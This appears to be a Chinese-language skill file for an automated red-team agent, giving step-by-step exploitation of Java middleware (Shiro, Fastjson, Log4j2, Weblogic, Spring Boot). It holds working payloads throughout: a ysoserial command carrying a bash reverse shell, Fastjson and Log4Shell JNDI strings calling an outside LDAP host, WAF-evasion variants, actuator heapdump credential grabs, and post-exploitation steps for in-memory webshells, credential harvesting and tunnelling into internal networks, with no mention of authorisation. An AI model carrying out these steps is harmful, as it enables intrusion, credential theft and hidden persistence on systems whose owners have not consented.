---
name: java-deserialization
description: Java 反序列化与中间件漏洞：Shiro/Fastjson/Log4j/Weblogic/Spring 的识别与利用，附各漏洞的指纹特征与利用条件
whenToUse: 目标是 Java 应用（Shiro、Spring Boot、Weblogic、Tomcat），或想找无需认证的 RCE 入口
role: exploit
enabled: true
---

# Java 反序列化与中间件漏洞

Java 应用在前台只看到一个登录页，但背后往往有一串无认证 RCE。**这些是最值钱的入口，优先试。**

## 一、先做指纹

```bash
# 用现有技能认框架
# web-fingerprint 认 CMS/框架；这里补 Java 专项特征

curl -sI http://<TARGET>/ | grep -i 'set-cookie\|x-powered-by\|server'
curl -s http://<TARGET>/actuator/health          # Spring Boot 特征
curl -s http://<TARGET>/actuator/env | head       # 泄露配置（含 AK/SK）
```

| 特征 | 目标 |
| --- | --- |
| `Set-Cookie: rememberMe=deleteMe` | **Shiro** |
| `X-Powered-By: JSF` / `.jsf` 后缀 | JSF 反序列化 |
| `/actuator/*` 可访问 | **Spring Boot**，优先找 env/heapdump |
| `Server: WebLogic` / `/console` | **Weblogic** |
| Fastjson 报错含 `autoType` | **Fastjson** |

---

## 二、Shiro（rememberMe 反序列化）

### 2.1 判定
```bash
curl -sI http://<TARGET>/ | grep -i rememberMe
# 返回 rememberMe=deleteMe → 存在 Shiro，且大概率可打
```

### 2.2 找 key
默认 key 直接能打，非默认要先爆破或从源码泄露拿：
```bash
shiro-key-bruteforce / Shiro_Key_Check
# 原理：用候选 key 加密一个合法序列化串，看服务端是否接受（返回 Set-Cookie 而非 500）
```

### 2.3 利用
```bash
# ysoserial 生成 gadget 链，再用 key 加密后放进 rememberMe
java -jar ysoserial.jar CommonsBeanutils1 'bash -i >& /dev/tcp/<HOST>/<PORT> 0>&1' > payload.ser
# 工具：shiro_attack / ShiroExploit 直接图形化打
```
**gadget 选择**：目标依赖里有 commons-collections 用 CC 链，有 c3p0 用 c3p0，都没有就用 `JRMPClient` 走二次请求。

---

## 三、Fastjson（autoType 绕过）

### 3.1 判定
```bash
# 发畸形 JSON 看报错是否含 fastjson 特征
curl -s -X POST http://<TARGET>/api -H 'Content-Type: application/json' -d '{"@type":"java.lang.AutoCloseable"'
```

### 3.2 版本对应的 payload

| 版本 | 手法 |
| --- | --- |
| < 1.2.24 | `@type: com.sun.rowset.JdbcRowSetImpl` + JNDI |
| 1.2.25-1.2.41 | `L` 前缀绕过：`@type: Lcom.sun.rowset.JdbcRowSetImpl;` |
| 1.2.42 | 双 `LL` 绕过 |
| 1.2.43-1.2.47 | `@type: [com.sun.rowset.JdbcRowSetImpl` 数组绕过 |
| 1.2.48-1.2.68 | `autoType` 关闭后找白名单类（`expectClass`） |
| 1.2.80+ | 需要特定 gadget + 缓存绕过 |

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<YOUR_HOST>:1389/Exploit","autoCommit":true}
```
**前提**：要么目标能出网到你的 LDAP，要么用本地 gadget（不依赖出网）。

---

## 四、Log4j2（CVE-2021-44228）

### 4.1 判定
```bash
# 往所有会写日志的地方塞 payload（User-Agent、参数、header）
curl -s http://<TARGET>/ -H 'User-Agent: ${jndi:ldap://<YOUR_HOST>:1389/a}'
# 在你那边监听：nc -lvnp 1389 或起 JNDIExploit
```
回连即命中。**注意**：只是回连证明存在，真正 RCE 需要 LDAP 返回可加载的恶意类。

### 4.2 绕过 WAF / 低版本 JDK
```
${${lower:j}ndi:ldap://...}         # 大小写混淆
${jndi:dns://...}                  # 只做 DNS 外带验证（不出网也能测）
${${env:NaN:-j}${env:NaN:-n}di:...} # 环境变量拼接
```

---

## 五、Weblogic

常见洞：

| CVE | 路径 | 说明 |
| --- | --- | --- |
| CVE-2020-14882 | `/console/css/%252e%252e%252fconsole.portal` | 未授权 + RCE，最常用 |
| CVE-2019-2725 | `/_async/AsyncResponseService` | XMLDecoder 反序列化 |
| CVE-2018-2628 | T3 协议 | ysoserial 直接打 |

```bash
# T3 协议检测
nmap -Pn -p 7001 --script weblogic-t3-info <TARGET>
# 利用工具：weblogicScanner / WeblogicTool
```

---

## 六、Spring Boot

### 6.1 Actuator 泄露（拿到就基本等于 RCE）
```bash
curl -s http://<TARGET>/actuator/env
curl -s http://<TARGET>/actuator/heapdump -o heap.hprof   # 里面常有明文口令
curl -s http://<TARGET>/actuator/mappings                  # 列出所有接口
```

### 6.2 已知链
- **Spring Cloud Function**（CVE-2022-22963）：`spring.cloud.function.routing-expression` header 注入 SpEL
- **Spring Cloud Gateway**（CVE-2022-22947）：`/actuator/gateway/routes` 注入 SpEL
- **Spring4Shell**（CVE-2022-22965）：Tomcat + JDK9+ 的 `class.module.classLoader` 写马

---

## 七、拿到 RCE 之后

1. **先稳**：确认能反复执行（别打一次就断）
2. **落内存马**：交给 `webshell-toolkit`（内存马比文件马更难查）
3. **找配置**：`application.yml`、环境变量里的数据库口令、AK/SK → 交给 `credential-attack` / 云原生技能
4. **打内网**：交给 `suo5-tunnel` / `chisel-tunnel`

## 记录要求

- 命中即调 `redteam_asset_upsert`，provenance 记 `shiro-rememberme` / `fastjson-autotype` / `log4j-jndi` 等
- 记录**依赖版本**（gadget 选择依据），下次同环境少走弯路
- DNS 外带验证成功但 RCE 未成，也要记（说明能出网，后续可换手法）